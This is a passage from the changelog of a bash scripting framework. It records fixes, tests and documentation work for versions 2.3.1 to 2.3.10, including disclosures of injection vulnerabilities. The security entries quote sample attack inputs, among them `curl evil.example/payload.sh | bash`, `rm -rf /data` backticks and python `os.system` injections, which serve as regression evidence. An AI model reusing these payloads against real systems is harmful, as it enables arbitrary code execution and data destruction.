  target directory did not exist** (bare redirect failure, reproduced). Both
  now auto-create the directory and fail with rc=1 and a typed message when
  the write itself is impossible — the guarded-write pattern of
  `ab::store::set`.

### Tests
- 29 new regression assertions across four suites (schema 13→26, ui 54→63,
  ini 21→23, config 70→75): canary injection proofs for field names and
  default values, set -e survival checks for every hardened function, rc
  contracts for the new gates, shadow/last-field regressions. Suite total:
  69/69 files green.

### Documentation
- **`docs/api/modules/schema.md` rebuilt on the real API** — it previously
  documented four ghost functions (`define`, `validate_strict`, `extend`,
  `apply_defaults`) and a fictional JSON-based `validate`. The page now covers
  all 9 real functions with 14 executed examples (block-by-block re-executed
  from the published page), the real rule table, the three 2.3.10 security
  contracts with executed canary demos, and a FAQ covering the fixed bugs.
- **`docs/api/modules/schema.ar.md` added** — full Arabic parallel reference
  with the same executed examples; wired into mkdocs nav (94 entries, 0
  missing). `docs/api/accuracy-audit.md` queue updated: schema.md moved from
  the rebuild queue to the fixed list (36 pages / ~390 ghost refs remain).

---

## [2.3.9] — 2026-12-14

### Security
- **jq filter injection in `ab::json::get` / `set` / `delete` (high).** The 2.3.8 fix
  closed the python/node paths but left the jq backend interpolating the caller's key
  into filter text (`.${key}`, `del(.${key})`) — misclassified as "residual (low)" in
  the 2.3.8 notes. Canaries proved it: a key like `zzz // $ENV.HOME` executed as an
  arbitrary jq expression and printed the environment value; `del('keep, .a')` deleted
  keys the caller never named; any jq build shipping the `system()` builtin turns the
  same vector into command execution. Keys are now split into path parts and passed as
  jq `--args` positional arguments, walked with `getpath` / `setpath` / `delpaths`
  (dots split; a standalone `[N]` part is a numeric index — the documented bracket
  form). Keys reach jq as data, never as filter text.
- **Arbitrary code execution via `ab::json::array_get` on the python backend
  (critical).** The index was interpolated into python source
  (`json.load(sys.stdin)[${idx}]`); `0 or __import__("os").system("touch canary")`
  executed code (canary file created during the 2026-12-14 audit). The index must now
  be a plain integer (`^-?[0-9]+$`, validated before any backend dispatch) and travels
  via argv / jq `--argjson` only.
- **Source injection via `ab::json::pretty` indent (high).** The indent value was
  interpolated into python and node source. It must now be a non-negative integer
  (validated once, before dispatch) and travels via argv on both interpreters.

### Fixed
- **`modules/arr` sort family silently dropped every element but the first (critical
  data loss).** `sort`, `sort_desc`, `sort_by` fed multi-line output into one
  `read -ra`, which consumes a single line — sorting `(banana apple cherry)` produced
  `(apple)`. The old test asserted only the first element and passed. All three now
  collect every line; empty arrays stay truly empty (no phantom `""` element). Tests
  assert full arrays.
- **`ab::arr::split` never split single-line input.** Its while-read loop produced one
  element per line — `"x=1,y=2"` stayed a single element. Now a `read -ra` with
  `IFS=${delim}` (empty fields preserved; trailing delimiter adds no trailing empty;
  empty input → empty array).
- **`ab::arr::random` aborted the caller on an empty array** — `$((RANDOM % 0))` is a
  division by zero and killed scripts under `set -e`. Now warns and returns 1.
- **`ab::arr::map` / `ab::arr::reduce` callback failures are deterministic now.** The
  outcome previously depended on the caller's context (silently tolerated inside
  `||`/`if`, caller-killing in a plain `x="$(map …)"`). Explicit rc capture: the
  callback's rc propagates, partial results survive, the caller never aborts (same
  contract as `task::reduce` since 2.3.6). Documented in `docs/api/modules/arr.md`.
- **`ab::file::backup` aborted on an unwritable backup directory** (`mkdir`/`cp`
  unguarded under `set -e`). Now fails clean with rc=1 and a typed
  `ERR_FILE_NOT_WRITABLE` error; the timestamp read is rescued.

### Documentation
- **Systematic accuracy audit of all API pages (`docs/api/accuracy-audit.md`, new).**
  New scanner `scripts/audit_docs.sh` imports every published module, dumps the real
  function set (`declare -F`) and checks every `ab::…` token referenced by
  `docs/api/modules/*.md` against it. Result on 2.3.9: 37 pages carry ~394 ghost
  references (functions that do not exist anywhere in the framework); the full
  inventory, the verified-clean list and the rebuild queue are published in the
  new report (wired into mkdocs nav).
- **Five worst pages rebuilt on the real API with executed examples:** `sys.md`
  (was documenting a fictional pid/ppid/kill API — now all 32 real functions),
  `os.md` (was documenting env_get/fqdn/uid — now all 39), `validate.md` (was
  documenting a fictional fluent API begin/field/errors — now all 35), `str.md`
  (was documenting length/capitalize/html_escape — now all 32), `time.md` (was
  documenting to_iso8601/throttle/sleep_until — now all 30). Every example in
  every page was executed before publication; outputs captured verbatim.
- **Arabic parallel reference added:** `sys.ar.md`, `os.ar.md`, `validate.ar.md`,
  `str.ar.md`, `time.ar.md` — complete faithful translations (not excerpts) with
  language-switch links on both sides and an "Arabic Reference" section in mkdocs nav.
- **Unambiguous broken cross-references fixed across remaining pages** with
  verified real equivalents so examples actually run: `ab::log::success` →
  `ab::log::info`, `ab::log::section "X"` → `ab::log::info "── X ──"`,
  `ab::validate::integer` → `is_integer`, `ab::validate::in_list` → `one_of`,
  `ab::os::cpu_count` → `ab::os::cpu_cores`, `ab::os::disk_free` →
  `ab::sys::disk_free`, `ab::os::load_average` → `ab::sys::load_avg`,
  `ab::sys::sleep` → `ab::time::sleep`, `ab::uuid::v4` → `ab::crypto::uuid`.
  `log.md` deliberately excluded (8 of its 18 documented functions are ghosts —
  full rebuild queued).
- **mkdocs fixes:** `log` nav entry pointed at `api/index.md` instead of
  `api/modules/log.md`; `store_advanced` and `log_advanced` were not in the nav at
  all; all 93 nav entries now verified against the filesystem (0 missing) and all
  relative links in the touched pages verified (0 missing).
- **`docs/api/modules/arr.md` rebuilt on the real API.** Removed nine phantom
  functions that never existed (`length`, `get`, `set`, `map_into`, `filter_into`,
  `each`, `sort_num`, `to_lines`, `sum`/`min`/`max`/`avg`), documented the 32 real
  functions with executed examples, corrected `sort_by` (a MODE, not a key function),
  documented the map/reduce callback-failure contract and the subshell caveat for
  in-place operations. Every example was executed against 2.3.9 before publishing.
- `docs/api/modules/json.md` Security Notes updated for 2.3.9 (jq backend closed;
  the 2.3.8 "residual (low)" claim corrected).
- `docs/security/audit-log.md`: Audit 4 section with all of the above, canary evidence
  included.

---

## [2.3.8] — 2026-12-13

### Security
- **Arbitrary code execution via `ab::json::set` / `delete` / `array_push` / `merge` on the
  python backend (critical).** The python runners interpolated caller data straight into
  python source (`d['${key}']='${value}'`, `json.loads('''${json1}''')`), so a VALUE like
  `x'; import os; os.system('touch canary'); 'y` — e.g. an environment variable flowing
  through `ab::json::from_env` — executed arbitrary code while still returning valid
  output (verified with a canary file during the 2026-12-13 audit). All mutation runners
  (`_ab_json_run_set_python`, `_ab_json_run_delete_python`, `_ab_json_run_push_python`,
  `_ab_json_run_merge_python`) now pass data exclusively through `sys.argv` — nothing is
  interpolated into the interpreter source. Adversarial keys/values round-trip verbatim.
- **Arbitrary code execution via `ab::json::get` keys on the python and node backends.**
  Keys were inlined as `data['${part}']` / `d['${part}']`. New argv-based path runners
  (`_ab_json_run_python_path`, `_ab_json_run_node_path`) iterate the path parts inside
  the interpreter; the `[N]` numeric-index form keeps its exact pre-fix semantics.
  `ab::json::query` remains BY DESIGN an arbitrary-expression interface (documented
  contract, same class as jq filters) — updated `docs/security/audit-log.md`.
- **`ab::dotenv::load` aborted under `set -e` on .env keys that are invalid shell
  identifiers** (e.g. `SOME-KEY`) — `export` failed and killed the caller. Such keys are
  now warned and skipped; valid keys still export. Same guard added to
  `ab::json::to_env` and `ab::env::defaults` / `ab::env::from_file`.

### Fixed
- **`ab::dotenv::validate` aborted under `set -e` in its core scenario.** The unguarded
  `val="$(ab::dotenv::get ...)"` returned 1 exactly when a required key was missing —
  the case validate() exists to report — killing the caller before any error message.
  The substitution is rescued; validate() now reports missing keys and returns 1.
- **`ab::env::defaults` aborted with "bad substitution" on invalid keys.** The indirect
  `${!key:-}` expansion rejects names like `MY-KEY` fatally under `set -e`. Keys are
  validated against `^[A-Za-z_][A-Za-z0-9_]*$` before any indirect use (both the
  KEY=VALUE pair path and the file path); invalid entries warn+skip, valid ones apply.
- **`ab::env::unset` / `ab::env::restore` aborted on readonly variables.** `unset` fails
  on readonly vars — both loops now skip them (`|| true`), matching the existing guard
  style of the restore loop.
- **`ab::dotenv::set` / `ab::dotenv::unset` aborted under `set -e` on unwritable target
  directories** — at the touch, the per-line tmp redirect, or the final mv. Both now
  fail fast with a clear error and rc=1, clean up the tmp file, and never abort.
- **`ab::dotenv::diff` aborted on missing input files** (redirection failure of the
  while loop). Missing files now produce a clear rc=1 error like the other functions.
- **Task-id counter race under the documented parallel pattern.** `ab::task::run_async … &`
  mints ids from several subshells of the same shell; the read-increment-write cycle on
  the counter file could interleave and mint duplicate ids. The cycle is now guarded by
  an atomic mkdir lock (bounded 25×10 ms wait; a dead holder degrades to the old
  unlocked behavior instead of hanging; the shell EXIT trap removes the lock with the
  tmpdir). Verified: 10 concurrent spawns → 10 unique ids, counter == 10.
- **store L2 reads could abort the caller under `set -e` (TOCTOU class).** In
  `ab::store::get`, `keys`, `ttl_get`, `evict_expired`, and the iteration helpers
  `values`/`dump`/`export`, the `head`/`tail` expiry-value reads failed unguarded when
  the L2 file vanished or became unreadable between the existence check and the read
  (concurrent eviction). All reads are rescued: degraded "no expiry"/"" instead of an
  aborted user script. Reproduced deterministically by mocking `head` to fail.

### Tests
- 29 new assertions across the affected suites, all reproducing the fixed aborts
  deterministically under real `set -euo pipefail` subshells (head-mock harness for the
  store TOCTOU class; forced-python-backend canary harness for the json injection
  class): test_store +7 (38), test_json +15 (36), test_env +5 (63), test_dotenv +5
  (22), test_task +7 (40, incl. the 10-way parallel id-uniqueness regression).
  Stability: test_task 3 consecutive runs, zero flakiness.

---

## [2.3.7] — 2026-12-13

### Fixed
- **`ab::watch::dir` polling fallback was modification-blind (root fix).**
  The no-inotify branch hashed the directory's file-NAME list only
  (`find | sort | md5sum`), so content modifications never changed the hash
  and the callback never fired; worse, the initial snapshot raced the first
  poll inside the background subshell, so a file created right after
  subscription could be swallowed silently. The fallback now diffs a
  path+mtime+size listing (`stat -c '%n %Y %s'` with a BSD `stat -f`
  fallback, taken synchronously in the caller's shell before the watcher
  forks) and emits per-file `CREATE`/`MODIFY`/`DELETE` events with the
  affected path. The diff runs on PATHS, not whole lines — a line-based comm
  reported every modification as a bogus CREATE+DELETE pair. Verified by
  execution: create, modify and delete each fire with the correct path.
- **`wid="$(ab::watch::file ...)"` captured "watch_1watch_1".** The internal
  id helper printed the id AND the public function printed it again — every
  command-substitution capture got the id doubled. The helper is now silent;
  public functions print the id exactly once.
- **A watcher started inside a command substitution deadlocked the caller.**
  The background loop inherited the substitution's stdout pipe, so `$(...)`
  blocked until the script exited (observed as a full test-runner hang).
  Watcher loops now run with stdout on /dev/null (stderr preserved): the
  capture returns immediately and the printed id remains a valid
  fire-and-forget handle. Callback stdout is discarded BY DESIGN — callbacks
  log via files or stderr.
- **`ab::watch::debounce` was a silent no-op** — it stored the window but no
  loop ever read it. The per-watcher millisecond window is now honored by the
  poll/file/dir loops (events inside the window are dropped; set it BEFORE
  starting the watcher, keyed by the id the watcher will receive).
- **Watchers survived their owning script (zombie-blind liveness).** The
  loops checked `kill -0 $PPID`, which succeeds on ZOMBIES — a terminated
  script lingered as a corpse until its parent reaped it and the watcher
  kept firing events the whole time (confirmed empirically: events fired 3+
  seconds after the owner was killed). Two root changes: (1) the owner anchor
  is now the script that CREATED the watcher — `$BASHPID == $$` for direct
  calls (anchor `$$`), `$PPID` for watchers created inside a command
  substitution (whose subshell dies immediately); (2) liveness checks are
  zombie-aware via `/proc/PID/stat` state (BSD `ps -o state` fallback) — a
  zombie owner counts as dead. Inotify branches additionally get a watchdog
  subshell that kills the watcher when the owner dies.
- `modules/watch/watch.sh` rewritten with these contracts documented inline;
  new regression suite `tests/modules/test_watch_dir.sh` (14 assertions:
  snapshot correctness, CREATE/MODIFY/DELETE with exact paths, bare-id
  capture, predicted-id debounce, stop semantics, and the zombie-liveness
  contract). Full suite: 69/69 green.
- **`ab::math::median` returned wrong values for any input beyond one
  value.** It collected values with `IFS=$'\n' read -ra`, but `read -ra`
  consumes only the FIRST line of a stream — a 5-value median returned
  sorted[0] (confirmed: `median 999 1536 1048576 2500000 52428800` → 999).
  Now uses `mapfile -t` and honors an empty input. Five regression
  assertions added to `tests/modules/test_math.sh` (33 green).
- **34 `((cond)) && action` set -e landmines converted to if-statements**
  across table/fmt/bench/progress/math. The false-condition path of such a
  list returns 1 and — as the last command of a loop body or function —
  aborted the CALLER's whole script under `set -euo pipefail`. Confirmed
  empirically: `ab::table::render` killed a 3-column render the first time
  a row cell was narrower than the header (`((len > cur))` false). This is
  the same class as the bench_core fix in 2.3.5; the remaining sites in
  table (2), fmt (10), bench (10), progress (5) and math (5, incl. avg's
  brace block) are now if-statements. The one-line `min`/`max` ternaries
  keep their `A || B` form — the trailing `||` branch guarantees rc=0.

### Documentation
- **Arabic cookbook (docs/cookbook/ar.md, 1455 lines)** — 26 production-grade
  recipes in 7 categories; every script executed successfully before
  publishing (26/26), every output a real output. Includes a golden-contracts
  section, a modules-usage matrix and an accuracy statement. Wired into
  mkdocs nav + cookbook index; all 85 nav links verified (0 missing).
- **Troubleshooting error table (TROUBLESHOOTING.md)** — 15-row bilingual
  error→cause→fix table; every message reproduced on 2.3.7 first.
- **watch API page rewritten (docs/api/modules/watch.md)** — the previous
  page documented a fabricated API (file_once, set_poll_interval,
  dir_recursive, is_watching, ms intervals, wrong callback arg order);
  the new page documents the real 11-function surface with both calling
  contracts, callback rules and the 2.3.7 fixes.

## [2.3.6] — 2026-12-13

### Security
- **Command injection via `ab::queue::to_array` and `ab::pipeline::to_array`
  (critical).** Both functions interpolated the caller-supplied ARRAY_NAME
  into `eval "${arr_name}=()"` and handed it to `read -ra`. A hostile name
  that parsed as shell code (e.g. `x]; touch /tmp/pwned; true`) executed
  arbitrary commands — confirmed empirically during the 2026-12-13 audit
  with a canary file; a name that failed to parse additionally aborted the
  user's whole script under `set -e`. Both functions now gate the name with
  `^[A-Za-z_][A-Za-z0-9_]*$` (the same gate the compat layer got in 2.3.5)
  and degrade to a loud stderr warning + rc=1 on rejection. Regression
  assertions added to `tests/modules/test_queue.sh` (7) and
  `tests/modules/test_pipeline.sh` (5), including canary-file proof that the
  injection never executes on either the empty or the items code path.

### Fixed
- **modules/ `set -e` audit batch 1 (mutex/lock/task/http).** Continued the
  P0 hardening with the `scan_cmdsubst.py` triage scanner over the four
  critical modules (44 raw sites → 7 real abort-capable fixes; the rest
  verified infallible: printf-based path helpers, always-0 producers like
  `assoc_get`/`mutex::owner`/`task::wait_any`, condition contexts):
  - `modules/http` `_ab_http_curl`: the bare `raw="$(curl ...)"` aborted the
    user's script under `set -e` on network errors (refused/DNS/timeout)
    BEFORE the status bookkeeping. The rc now propagates explicitly,
    `_AB_HTTP_LAST_STATUS` is always set (curl's `000` convention when no
    response arrived) and the body is still printed.
  - `modules/http` `download`: `capability::get` returns 1 BY DESIGN when no
    backend exists — the bare assignment aborted the script instead of
    reaching the intended `*` fallback (same class as the five capability
    fixes in 2.3.5).
  - `modules/task` `reduce`: a failing callback aborted the caller before
    the accumulator could be printed; the rc now propagates as reduce's rc
    with the last accumulator still printed (same pattern as `cache::memoize`).
  - `modules/task` `throttle`: `awk "1.0/${rate}"` aborted on a zero, empty
    or non-numeric rate. Now a loud warning + `delay=0` (no throttling); the
    charset guard also blocks awk-program injection before the value is
    interpolated into the BEGIN block; fractional rates (0.5/s) keep working.
  - `modules/task` `wait`/`status`/`exit_code`: three `[[ -f f ]] &&
    var=$(cat f)` reads raced concurrent task cleanup (file vanished between
    the existence check and the read) — TOCTOU, same class fixed in
    `runtime/cache.sh` in 2.3.5; now degrade to the documented empty/miss
    paths.
  - Robustness regressions added to `tests/modules/test_task.sh` (9) and
    `tests/modules/test_http.sh` (6): reduce rc-propagation, throttle
    degradation for 0/empty/non-numeric/fractional rates, curl hard failure
    status contract, no-backend download path — all offline-deterministic.

### Notes
- The 2026-12-13 scheduled test run re-ran the three time-sensitive suites
  (`test_lock.sh`, `test_kernel.sh`, `test_stress.sh`) 5 consecutive times
  each after a full 68/68 green run: zero flakiness, stable durations.

---

## [2.3.5] — 2026-12-12

### Fixed
- **Byte-reproducible `ab build`.** Generated artifacts (`generated/autoload.map`,
  `generated/index.sh`, `generated/manifests.cache`, `ab bundle` output) iterated
  manifests in raw `find(1)` order — filesystem-dependent — and stamped a volatile
  `# Generated: <UTC>` header, so two builds of identical sources produced different
  bytes and dirtied `generated/` on every run. Iteration is now `LC_ALL=C sort -z`
  and headers carry the stable tool version (`# Generator: ab vX.Y.Z`). New hermetic
  regression suite `tests/integration/test_build_determinism.sh` (8 assertions):
  two consecutive `ab build` + `ab bundle` runs in a scratch copy must be
  byte-identical; header stability and sorted inventory asserted.
- **Command-injection surface in the compat layer's legacy eval fallbacks**
  (follow-up to the 2.3.3 audit, recommendation #2 implemented). `assoc_get/set/
  has/unset/keys` fallback templates interpolate the array NAME and KEY into an
  eval string; a non-identifier name could never reference a real variable — its
  only possible effect was executing attacker text. New internal gates
  `ab::compat::_safe_name` (strict identifier check) and `ab::compat::_safe_key`
  (inert charset for fallback-path keys) refuse unsafe input and degrade to the
  documented contracts (empty / false / clean no-op / warn+rc=1) instead of eval.
  The bash 4.3+ nameref fast path still accepts arbitrary keys — unchanged.
  `ab::compat::assoc_count NAME VAR` now validates BOTH the array name and the
  output VAR; an invalid VAR fails loudly (stderr warning + count on stdout +
  rc=1) instead of eval-interpolating whatever text arrived.
- **`set -u` contract violation in the same fallbacks** (found while writing the
  new suite): bash fires "unbound variable" on `${undeclared[sub]}` even WITH a
  `:-` default, so `assoc_get` on an undeclared name aborted instead of printing
  the empty string under `set -euo pipefail`. Every legacy eval now runs through
  `ab::compat::_fallback_eval`, which wraps the expansion in the `set +u` dance
  (the same workaround `assoc_count` already had).
- **`ab::cap::{json_get,http_get,sha256,b64_encode,b64_decode}` aborted the whole
  user script under `set -e` whenever no backend was installed.** `ab::capability::get`
  returns 1 BY DESIGN for a missing backend; the bare assignment propagated that
  as a fatal error instead of reaching the intended `case *` fallback. All five
  now rescue with `|| printf ''`.
- **L2 cache TOCTOU races under concurrent eviction.** `head -1` expiry reads in
  `ab::cache::l2::get/l2::has/evict_expired` aborted if the entry file vanished
  between the `-f` check / `find` listing and the read (evict_expired deletes
  files concurrently). Rescued with `|| printf ''` — an empty expiry is already
  handled as a miss. `ab::cache::get`'s `l2::has → l2::get` race now degrades to
  a miss; `ab::cache::memoize` no longer aborts when the wrapped producer fails —
  it prints the partial output, propagates the exit status, and does NOT cache
  failed output.
- **`tests/bench_core.sh` crashed in default (non-quiet) mode** — `_bench()`
  printed its progress table to stdout, corrupting the captured numeric average
  (`ms=$(_bench …)`), so arithmetic received the label text ("minimal: unbound
  variable"). Progress now goes to stderr. Also `_section()` used
  `[[ … ]] && printf`, which under `set -e` aborted `--quiet` runs at the first
  section (false guard returns 1); converted to if-form. Both modes verified
  green (17 passed / 0 failed).

### Added
- **`tests/runtime/test_compat.sh`** — first dedicated compat-layer suite
  (35 assertions): arbitrary-key literal storage on the nameref path, injection
  attempts proven side-effect free on the fallback path, `assoc_count` VAR
  validation, `set -u` restoration, legacy indexed-array semantics.
- **`tests/integration/test_build_determinism.sh`** — byte-reproducibility
  regression (see Fixed above).
- **`docs/security/audit-log.md`** — "FIXED (follow-up round, 2026-12-12)"
  section documenting the compat gating; recommendation #2 marked DONE.

---

## [2.3.4] — 2026-12-11

### Fixed
- **`ab::task::run_async` minted colliding task ids for every task in a shell.** The id counter lived in an in-memory global, but the documented usage `TID="$(ab::task::run_async …)"` executes inside a command-substitution subshell — the increment died with the subshell, so **every** task got the same id `task_1` and their `.status`/`.rc`/`.out` files in the per-shell tmpdir overwrote each other (concurrent tasks clobbered each other's state; `wait_all` raced; a teardown error `task_1.rc: No such file or directory` appeared when several workers wrote the same path). The counter is now **file-backed** inside `_AB_TASK_TMPDIR` (private per shell, sequential minting by design — background workers never mint ids — so no locking is needed). Regression section added to `tests/modules/test_task.sh` ("Unique task IDs"): three `$()`-captured ids must be pairwise distinct and each task must reach `done` independently.
- **`ab::task::run_parallel` / `ab::task::run_pool` leaked minted task ids into the caller's stdout** (each internal `run_async` prints its id); output is now redirected, so pool/parallel stdout contains only the caller's own data.

### Docs
- **New: `docs/for-ai-models.md`** — the complete guide for AI models (ChatGPT, Claude, DeepSeek, Gemini, Copilot…): what AstraBash is with verified facts (46 modules / 995 functions / 15 runtime files / 66 green suites / 5 boot modes / MIT), the exact 3-step usage model, the verified core runtime API (including the predicate semantics of `ab::loaded` / `ab::available` — *not* listers), a complete table of **all 46 modules** grouped in 8 categories with per-module version and exported-function count (generated programmatically from the manifests, total 995), three complete copy-paste-run scripts (each executed before publication), the 8 golden rules that keep generated scripts alive (quoting, subshell mutation loss, `BASHPID` vs `$$`, log streams, argument-style helpers, `set -euo pipefail`, banner stream, task-id pattern), the error-handling model, a "verify before you document" recipe (`type ab::X::fn`) and an AI FAQ. Linked from the README header ("AI-Friendly Guide") and from `mkdocs.yml` nav.
- **New: `examples/` — four runnable, tested example programs** (each executed against 2.3.4 before publishing, with a bilingual EN/AR README explaining the code line by line, and a verified function-signature table per example):
  - `examples/hello/` — minimal boot + `str`/`fmt`/`log` (also documents that INFO/DEBUG go to stdout and WARN/ERROR/FATAL to stderr)
  - `examples/backup-rotation/` — timestamped backups via `ab::file::backup`, sha256 verification, oldest-first retention rotation
  - `examples/parallel-batch/` — `ab::task::run_pool` fan-out + explicit `run_async`/`wait_all`/`output` pattern (documents why `$()` capture is now safe)
  - `examples/cli-tool/` — `cli` module: flags, options, subcommands, automatic `--help`/`--version`
- **Fixed fabricated API reference: `docs/api/modules/uuid.md`** documented `ab::uuid::v4` / `ab::uuid::v1` / `ab::uuid::nil` — functions that **do not exist** anywhere in the codebase (there is no `uuid` module; `grep -rn "ab::uuid::" --include="*.sh"` returns nothing). The page now documents the real, verified API: `ab::crypto::uuid` (RFC-4122 v4 via kernel → `uuidgen` → `python3` → pure-bash fallback, implementation order verified) + `ab::validate::is_uuid` (format regex), each with copy-paste examples that were executed, and an explicit accuracy warning about the old fabricated names.
- **Fixed broken README quick-start example**: `ab::log::success` is not a real function (removed; the 2 occurrences would fail on a user's machine) → replaced with `ab::log::info`. Module badge updated from the stale "29+" to the verified **46**.
- **Fixed link rot in `docs/api/modules/log_advanced.md` and `store_advanced.md`** ("supplements the ain … API reference" → proper `[main … API reference]` link).
- `mkdocs.yml`: nav gains "For AI Models" (top-level, second position) and "Runnable Examples (tested)"; all 82 nav references re-verified against the filesystem (0 missing).
- `README.md`: top navigation now offers Quick Start → **AI-Friendly Guide** → **Runnable Examples** → API Reference; Links table gained the AI-models guide and the examples rows.

### Verified
- Full test suite: **66/66 test files green** after the task-module fix (24 assertions in `test_task.sh` including the 4 new regression assertions).
- Every function name, number and example written into the new documentation was verified by execution (`type ab::X::fn`, live probes of `ab::str::trim`, `ab::fmt::bytes`, `ab::fmt::bytes 1048576 → 1.0 MB` truncation semantics, `ab::crypto::uuid` uniqueness, `ab::validate::is_uuid` accept/reject, `ab::task::run_pool`, `ab::cli::*` flags/options/commands, `ab::time::now`).

---

## [2.3.3] — 2026-12-11

### Security
- **CRITICAL: `ab::store::import FILE [STORE]` executed file content as shell code.** The import loop ran `eval "ab::store::set \"${key}\" ${value} …"` over every line of an untrusted file, so lines like `TOKEN=$(curl evil.example/payload.sh | bash)` or ``LEGACY=`rm -rf /data` `` executed their embedded command substitutions/backticks, and a hostile key (`INJ_KEY"; rm -rf …`) escaped the quoting entirely. The loop is now eval-free: parameter-expansion parsing, one matching quote pair stripped from values, optional `export ` prefix handled, everything stored **literally**. Regression-tested in `tests/modules/test_store.sh` ("Import (no-eval)" section asserts the malicious payloads never execute and are stored verbatim).
- **HIGH: `runtime/compat.sh` re-parsed every associative-array key as shell syntax** (`eval "${arr}[${key}]=…"`) — the shared primitive behind registry, store, mutex, template and task state. Any key containing `"`, `$(`, backticks, `;`, `]` or spaces either threw syntax errors or executed injected code (discovered by the new store-import security test). All five assoc operations (`get/set/has/unset/keys`, plus `count`) now use **namerefs** on bash — keys and values are never re-parsed. A memoized `ab::compat::_is_assoc` check keeps the hot path fork-free (one `declare -p` per distinct array name per process, then cached). The zsh branches intentionally remain eval-based (zsh is unavailable in this environment — migrating them is tracked in `docs/security/audit-log.md`).

### Fixed
- **`generated/index.sh` embedded absolute build-machine paths** (46 entries like `/home/<user>/AstraBash/modules/git`) — meaningless on any other clone and a portability break for the tracked build artifact. `ab build` now emits repo-relative paths (`modules/git`). Regression test added: `tests/integration/test_build_artifacts.sh` (new test file, 10 assertions: assets exist/non-empty, zero absolute paths in inventory lines, ≥40 modules listed, autoload.map well-formed with 997 entries, spot-checked mappings).
- **`ab::template` context restore — hostile snapshot keys hardened**: keys are validated (`^[A-Za-z_][A-Za-z0-9_.-]*$`) before being interpolated into the decode eval; invalid keys are skipped with a `[template] WARN` instead of breaking the eval string. Values remain `%q`-quoted (safe decode by design).

### Added
- **Security audit log**: `docs/security/audit-log.md` — the first systematic eval audit (every `eval` in `runtime/`, `modules/`, `bin/ab` inventoried and classified FIXED / VALIDATED / BY DESIGN, with the injection repros, the fix description and four concrete follow-up recommendations including a zsh CI job and nameref migration for the remaining call-by-name sites).
- **Resolver alias API tests**: `tests/runtime/test_resolver.sh` gains an 11-assertion section covering the previously untested documented aliases — `ab::resolver::get_deps` (required + optional deps listed; unknown module → rc 1; missing id → rc 2), `ab::resolver::resolve_dep_order` (deps precede dependant; output identical to `resolve_list`), `ab::resolver::has_cycle` (clean → rc 1, cycle → rc 0, breaks cleanly after cleanup) — using a synthetic `qa_dep_*` dependency chain registered in-process (no shipped module declares deps today, so a fixture was required for meaningful assertions).

### Verified
- Full test suite: **66/66 test files green** (65 + the new `test_build_artifacts.sh`).
- Flakiness check: `runtime/test_lock.sh`, `runtime/test_kernel.sh`, `integration/test_stress.sh` × 5 consecutive runs each — all green, stable durations (no flapping).

---

## [2.3.2] — 2026-12-11

### Fixed
- **`modules/mutex` — `release` rejected the rightful owner inside subshells.** Ownership is recorded with `${BASHPID:-${$}}` at acquire time, but `release` still compared against `$$` — inside command substitutions/subshells `$$` is the *parent* shell's pid, so `ab::mutex::with` (and any acquire+release pair) failed with `[mutex] WARN: owned by PID …, not us` when used inside `$( … )`, leaving the lock directory behind. `release` now compares against the same `BASHPID` value acquire writes; cross-process releases are still refused (regression-tested).
- **`tests/modules/test_mutex.sh` — the Wait scenario depended on the very defect above**: a background subshell released a lock owned by the parent shell, which correct per-process ownership refuses. The scenario now exercises the rightful pattern (the background subshell acquires its own lock, then releases it) and still verifies that `ab::mutex::wait` returns once the lock is freed.
- **`modules/file` — `ab::file::lock` recorded `$$` instead of the real process id** in the `.lock` file (misleading ownership record when called from a subshell); now `${BASHPID:-${$}}`.
- **`modules/proc` — `ab::proc::lock_pid` wrote `$$` to the singleton pidfile** — inside subshells/command substitutions the pidfile pointed at the parent shell, breaking the single-instance guard for the actual process; now `${BASHPID:-${$}}`. The no-argument defaults of `ab::proc::parent`, `ab::proc::cpu_pct` and `ab::proc::mem_pct` also now refer to the real current process.
- **Atomic-write temp files could collide**: `modules/dotenv` (`set`/`unset`), `modules/store` (`set`) and `modules/spinner` (`run_with` id) named temp files/id with `$$` — two concurrent subshells of the same shell writing the same file targeted the same temp path and clobbered each other. Names now use `${BASHPID:-${$}}` (unique per process).
- **`tests/runner.sh` — duration timer inflated ×1000** (reported `Total: 65 in 41614000ms` for a ~42 s run): a literal `000` was appended to the already-millisecond `date +%s%3N` output. A new `_runner_now_ms` helper validates the clock output (13+ numeric digits) and falls back to seconds padded to milliseconds on `date` implementations without `%3N` (BSD/busybox). Duration now reports accurately (e.g. `42946ms`).

### Changed
- **Tests — 12 fragile `printf '%s' "$X" | grep -q` assertion sites replaced with bash-native matches** (`[[ == ]]` / `=~`) in `tests/modules/{http,log,crypto,ui,time,file,json,cli}.sh` and `tests/runtime/test_kernel.sh`:
  - removes the SIGPIPE race (exit 141 under `set -e -o pipefail`) where `grep -q` exited early while the writer was still producing output
  - fixes vacuously-true assertions where the pipe fed grep the *PASS banner* instead of the variable (`log` structured output, `file` find — the banner text itself contained the pattern)
  - fixes broken assertions where the pipe split `_t_true`'s argument list (`http` POST body, `cli` help/version/error, `json` keys, `kernel` event handlers)
  - `test_ui.sh` gains a `_t_regex` helper for the two regex assertions (numbered-list digits, dash-list line-start marker); `_t_contains` is now strictly literal

### Added
- **Regression tests** — `tests/modules/test_mutex.sh` "Subshell Ownership (BASHPID)" section (6 assertions: acquire+release inside `$(…)`, `with` inside `$(…)`, lock freed for the parent, foreign release refused, lock stays with the owner); `tests/modules/test_proc.sh` "PID files (BASHPID)" section (numeric pid recorded, subshell BASHPID ≠ `$$`, `release_pid` removes the file); `tests/modules/test_file.sh` "Lock ownership (BASHPID)" section (numeric owner pid, subshell BASHPID ≠ `$$`).

### Docs
- `docs/api/modules/mutex.md` — new "Ownership rules" section under `ab::mutex::release`: BASHPID semantics, what succeeds/refuses, copy-paste examples for subshell use.
- `docs/api/modules/proc.md` — documented the previously missing singleton guard API (`ab::proc::lock_pid`, `ab::proc::release_pid`) with a complete runnable example.

### Verified
- Full test suite: **65/65 test files green** (`Total: 65 in 42946ms` — timer now accurate), repeated runs stable.

---

## [2.3.1] — 2026-12-11

### Fixed
- **`runtime/resolver.sh` — CRITICAL: the dependency resolver was an empty (0-byte) file.** The entire autoload/import subsystem was broken (`ab::resolver::resolve` and `ab::resolver::resolve_list` did not exist), which made `ab::import` fail with exit 127 for every module and caused 46 of 65 test files to fail. Implemented the full resolver:
  - `ab::resolver::resolve MODULE_ID` — deterministic topological load order (dependencies first, one per line), memoized
  - `ab::resolver::resolve_list "ID ..."` — combined resolution for multiple roots
  - `ab::resolver::check_cycles` — circular-dependency detection across the whole registry (used by `ab doctor`)
  - `ab::resolver::reverse_deps MODULE_ID` — reverse dependency lookup
